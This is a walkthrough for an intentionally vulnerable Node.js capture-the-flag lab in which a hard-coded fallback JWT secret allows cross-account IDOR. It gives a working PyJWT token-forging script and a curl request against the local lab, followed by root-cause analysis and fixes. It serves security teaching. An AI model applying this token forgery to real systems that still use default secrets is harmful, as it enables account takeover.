# JWT IDOR — Walkthrough

| | |
|---|---|
| **Vulnerability** | Guessable JWT signing secret → forged token → cross-account IDOR |
| **App** | [`vuln-apps/jwt-idor/app/`](../app/) |
| **Stack** | Node.js, Express, EJS, JSON Web Tokens, SQLite, Docker |

## Running locally

The easiest way is from the repository root:

```bash
python3 launch.py
```

Choose **JWT IDOR** (or run `python3 launch.py --lab jwt-idor`). The launcher builds the container, injects the demo flag through `FLAG`, and serves the lab on <http://localhost:3003>.

To run it by hand:

```bash
cd vuln-apps/jwt-idor/app
docker build -t ivwa-jwt-idor .
docker run --rm -p 127.0.0.1:3003:3000 -e FLAG='IVWA{demo}' ivwa-jwt-idor
```

Open <http://localhost:3003>. On first start the app creates a SQLite database at `/app/data/jwt-idor.db`, creates the `users` table, and seeds the administrator. Restarting the container resets the database and any accounts you registered. If you omit `FLAG`, the admin dashboard simply has no flag to display; the launcher injects a demo flag automatically.

The app falls back to the sample signing secret `your-secret-key` when no `JWT_SECRET` environment variable is set. This walkthrough assumes that sample value is left in place.

## The vulnerability

The signing secret has an insecure default committed to the source code:

```js
export const JWT_SECRET = process.env.JWT_SECRET || "your-secret-key";
```

After login, the server signs a JWT with that secret and places it in an `auth-token` cookie:

```js
const token = jwt.sign(
  { id: user.id, username: username },
  JWT_SECRET,
  { expiresIn: "1h" },
);
res.cookie("auth-token", token, { httpOnly: true });
```

The dashboard route verifies the token, then compares the ID in the URL with the ID inside the token:

```js
const urlParamId = Number(req.params.id);
const userId = req.user.id;

if (urlParamId !== userId) {
  return res.status(403).render("fake", { error: null, email: null, id: null });
}

const user = findUserById.get(userId);
const flag = user.id === 1 ? process.env.FLAG || null : null;
return res.render("dashboard", { error: null, user, flag });
```

That ownership check is only as trustworthy as the token's `id` claim. Because the fallback secret `your-secret-key` is public in the source code, anyone can sign a token carrying someone else's `id`. The route then compares the URL ID with the attacker-supplied token ID, sees them match, and loads the requested record.

The database is initialized automatically with a protected administrator at `id = 1` and a random, discarded password hash. Its dashboard displays the runtime `FLAG`. The application-level flaw is an IDOR: a client-supplied identifier selects that record. The weak JWT secret removes the only boundary that was supposed to make the identifier trustworthy.

## Exploit steps

1. Start the app as described above and open <http://localhost:3003>.
2. Register a regular account, for example:

   ```text
   username: bob
   email:    bob@example.test
   password: bobpass
   ```

   The seeded administrator occupies `id = 1`, so the first account you register gets `id = 2`.

3. Log in as Bob. The app redirects to `/dashboard/2` and shows Bob's profile. The `auth-token` cookie is `HttpOnly`, so read it from the browser developer tools or from a curl cookie jar.

4. Decode the JWT payload (the middle Base64URL segment) to see the claims:

   ```json
   {
     "id": 2,
     "username": "bob",
     "iat": 1763930000,
     "exp": 1763933600
   }
   ```

5. Try Bob's session against the administrator's dashboard directly:

   ```text
   http://localhost:3003/dashboard/1
   ```

   The route returns `403 Forbidden` and renders the `fake` view. The large Base64 blob in that view is a deliberate time-waster: repeated decoding yields `Successfully wasted time. Six Sevennnnnnnnnnnn`. It is not part of the exploit.

6. Because the app still falls back to the sample `JWT_SECRET` value `your-secret-key`, forge a token carrying the administrator's `id`. With PyJWT installed (`pip install pyjwt`):

   ```python
   import time
   import jwt

   now = int(time.time())
   forged = jwt.encode(
       {
           "id": 1,
           "username": "admin",
           "iat": now,
           "exp": now + 3600,
       },
       "your-secret-key",
       algorithm="HS256",
   )
   print(forged)
   ```

7. Send the forged token as the `auth-token` cookie:

   ```bash
   curl -s -b "auth-token=$FORGED" http://localhost:3003/dashboard/1
   ```

   The response is now the administrator's dashboard. The URL ID (`1`) matches the forged token's `id` (`1`), so the route's check passes, the SQLite lookup loads the admin record, and the flag block renders the runtime `FLAG`. With the launcher, that is the injected demo flag; in a manual run it is whatever you passed as `-e FLAG=...`.

## Root cause

- **Predictable signing key:** The app falls back to a known sample secret committed to source, and nothing forces the operator to replace it. HS256 is symmetric, so anyone who knows the secret can mint valid tokens.
- **Identity taken from the token claim:** The app trusts `req.user.id` without binding it to a server-side session or verifying the user against the database. Changing the claim is enough to impersonate the privileged account.
- **IDOR-prone routing:** A user ID in the URL controls which record is loaded. The ownership check compares that value with an equally attacker-controlled token value, so it provides no real protection when the token can be forged.
- **Sensitive data gated only by that claim:** The flag is attached to the administrator record, but the only thing standing between an attacker and that record is the forgeable token.
- **Weak verification configuration:** `jwt.verify(token, secret)` does not restrict accepted algorithms or validate issuer/audience; those omissions are not the primary bug here but make the verification less explicit.

The `fake` decoy page makes the forbidden path look interesting, but the bypass is in the signing key and trust model, not in decoding the comment.

## How to fix it

Use a high-entropy secret that is required at startup, never ship a usable default, and make authorization depend on a server-verified identity rather than a URL parameter:

```js
// Startup: fail fast if the secret is missing or weak.
if (!process.env.JWT_SECRET || process.env.JWT_SECRET.length < 32) {
  throw new Error("JWT_SECRET must be set to at least 32 high-entropy characters");
}

// Issuing a token: identify the user with the standard `sub` claim.
const token = jwt.sign(
  { username: user.username },
  process.env.JWT_SECRET,
  { algorithm: "HS256", subject: String(user.id), expiresIn: "15m" },
);

// Middleware: verify only the expected algorithm, then load the user from SQLite.
const findUserById = db.prepare(
  "SELECT id, username, email, role FROM users WHERE id = ?"
);

const decoded = jwt.verify(token, process.env.JWT_SECRET, {
  algorithms: ["HS256"],
});
const user = findUserById.get(Number(decoded.sub));
if (!user) return res.status(401).end();
req.user = user;
```

Generate the secret randomly and keep it out of version control:

```bash
node -e 'console.log(require("crypto").randomBytes(48).toString("base64url"))'
```

Then change the route so the identity comes from the authenticated session, not from a user-controlled URL segment:

```js
router.get("/dashboard/me", verifyToken, getDashboard);
```

```js
export async function getDashboard(req, res, next) {
  try {
    // req.user was loaded from SQLite by verifyToken.
    const user = req.user;
    const flag = user.role === "admin" ? process.env.FLAG : null;
    return res.render("dashboard", { error: null, user, flag });
  } catch (err) {
    next(err);
  }
}
```

The fix examples assume a server-managed `role` column (with the seeded administrator marked `admin`) so that privileged access is checked by role rather than by a hard-coded ID. The important part is that the identity comes from a verified session and the database, not from the URL or an unsigned claim.

Additional hardening:

- Sign tokens with a stable `sub` claim containing the user ID and look the user up again on each request. Do not trust a `username` or `role` claim for authorization; read current data from the database.
- Keep tokens short-lived, validate `exp` strictly, and rotate the signing key after any exposure. Rotating `JWT_SECRET` immediately invalidates forged tokens.
- Set cookies with `HttpOnly`, `SameSite=Lax` or `Strict`, and `Secure` under HTTPS. Add CSRF protection for state-changing routes if cookies are used for authentication.
- Remove the hard-coded fallback from `src/config.js`; require `JWT_SECRET` at startup and ship only an empty placeholder in an environment example file. Prefer an external identity provider or server-side sessions when hand-rolled JWT issuance is not required.
- Remove decoy comments from production code; they add confusion without adding security.

## Design notes

- The app uses Node's built-in SQLite driver (`node:sqlite`). The database file is created automatically at `/app/data/jwt-idor.db` on first start; there is no separate database container or schema-import step.
- The seeded `admin` account uses a bcrypt hash of a random password that is not stored anywhere, so the intended path is forging a token rather than guessing credentials.
- Restarting the container resets the database and any users you registered, giving each attempt a clean state.
- Login cookies are `HttpOnly`; in a browser, read the token from the Application/Storage panel or use a cookie jar rather than `document.cookie`.
- The `fake.ejs` Base64 comment is an intentional joke and not a vulnerability clue.
- The flag is supplied through the `FLAG` environment variable at container start and is not committed to the repository. The launcher injects the demo flag automatically.
- Documentation sits outside `app/`, so the Docker build context does not include this walkthrough.
